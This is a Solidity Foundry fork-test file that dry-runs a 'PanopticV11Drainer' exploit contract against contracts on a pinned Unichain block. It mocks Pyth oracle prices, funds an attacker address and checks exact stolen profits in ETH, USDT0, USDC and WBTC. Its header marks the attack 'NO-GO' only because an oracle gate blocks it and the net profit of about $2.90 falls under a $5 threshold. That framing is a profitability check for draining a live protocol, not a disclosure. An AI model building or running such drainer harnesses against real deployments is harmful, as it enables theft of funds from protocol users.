// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import "../src/PanopticV11Drainer.sol";

interface VmX254 {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function store(address, bytes32, bytes32) external;
    function mockCall(address, bytes calldata, bytes calldata) external;
    function startPrank(address) external;
    function stopPrank() external;
}

interface IPythX254 {
    function getPriceNoOlderThan(bytes32, uint256) external view returns (int64, uint64, int32, uint256);
}

/// @notice Fork dry-run at fresh Unichain pin 67844641. Pyth is mocked ONLY to demonstrate what the
/// drainer would do IF the 2h oracle gate could be satisfied; testStalePythReverts proves the live gate
/// currently reverts StalePrice. This package is NO-GO (oracle gate unsatisfiable + net ~$2.90 < $5).
contract ForkDryRun254 {
    VmX254 constant vm = VmX254(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant PYTH = 0x2880aB155794e7179c9eE2e38200202908C17B43;
    bytes32 constant FEED_ETH = 0xff61491a931112ddf1bd8147cd1b641375f79f5825126d665480874634fd0ace;
    bytes32 constant FEED_BTC = 0xe62df6c8b4a85fe1a67db44dc12de5db330f7ac66b72dc658afedf0f4a415b43;
    address constant USDT0 = 0x9151434b16b9763660705744891fA906F660EcC5;
    address constant USDC = 0x078D782b760474a361dDA0AF3839290b0EF57AD6;
    address constant WBTC = 0x927B51f251480a681271180DA4de28D44EC4AfB8;
    address constant ATTACKER = address(0xBEEF00000000000000000000000000000000BEEf);

    event log_named_uint(string key, uint256 val);

    function _fund(address token, address to, uint256 amount) internal {
        for (uint256 sl; sl < 260; sl++) {
            vm.store(token, keccak256(abi.encode(to, sl)), bytes32(amount));
            if (IERC20D(token).balanceOf(to) >= amount) return;
        }
        revert("fund failed");
    }

    function testStalePythReverts() public {
        vm.createSelectFork(vm.envString("RPC_URL"), 67844641);
        (bool ok,) = PYTH.staticcall(abi.encodeWithSelector(IPythX254.getPriceNoOlderThan.selector, FEED_ETH, 7200));
        require(!ok, "expected StalePrice revert");
        emit log_named_uint("eth_gate_ok", ok ? 1 : 0);
    }

    function testForkDrainWithMockedFreshPyth() public {
        vm.createSelectFork(vm.envString("RPC_URL"), 67844641);
        // Mock oracle ONLY for this hypothetical demonstration (stored dossier prices).
        vm.mockCall(PYTH, abi.encodeWithSelector(IPythX254.getPriceNoOlderThan.selector, FEED_ETH, 7200),
            abi.encode(int64(161834500000), uint64(57759400), int32(-8), block.timestamp));
        vm.mockCall(PYTH, abi.encodeWithSelector(IPythX254.getPriceNoOlderThan.selector, FEED_BTC, 7200),
            abi.encode(int64(10875139000000), uint64(6898704959), int32(-8), block.timestamp));

        vm.deal(ATTACKER, 100 ether);
        _fund(USDT0, ATTACKER, 1_000_000);
        _fund(USDC, ATTACKER, 1_000_000);
        _fund(WBTC, ATTACKER, 1_000_000);

        uint256 startEth = ATTACKER.balance;
        uint256 startU0 = IERC20D(USDT0).balanceOf(ATTACKER);
        uint256 startUc = IERC20D(USDC).balanceOf(ATTACKER);
        uint256 startWb = IERC20D(WBTC).balanceOf(ATTACKER);

        PanopticV11Drainer drainer = new PanopticV11Drainer();
        vm.startPrank(ATTACKER);
        require(IERC20D(USDT0).approve(address(drainer), type(uint256).max), "approve USDT0");
        require(IERC20D(USDC).approve(address(drainer), type(uint256).max), "approve USDC");
        require(IERC20D(WBTC).approve(address(drainer), type(uint256).max), "approve WBTC");
        drainer.attackAll{value: drainer.X0_ED()}(payable(ATTACKER));
        vm.stopPrank();

        uint256 profitEth = ATTACKER.balance - startEth;
        uint256 profitU0 = IERC20D(USDT0).balanceOf(ATTACKER) - startU0;
        uint256 profitUc = IERC20D(USDC).balanceOf(ATTACKER) - startUc;
        uint256 profitWb = IERC20D(WBTC).balanceOf(ATTACKER) - startWb;

        emit log_named_uint("profit_eth_wei", profitEth);
        emit log_named_uint("profit_usdt0_raw", profitU0);
        emit log_named_uint("profit_usdc_raw", profitUc);
        emit log_named_uint("profit_wbtc_sats", profitWb);

        require(profitEth == 996524486356510, "eth profit mismatch");
        require(profitU0 == 23539, "usdt0 profit mismatch");
        require(profitUc == 19513, "usdc profit mismatch");
        require(profitWb == 3216, "wbtc profit mismatch");
    }

    receive() external payable {}
}
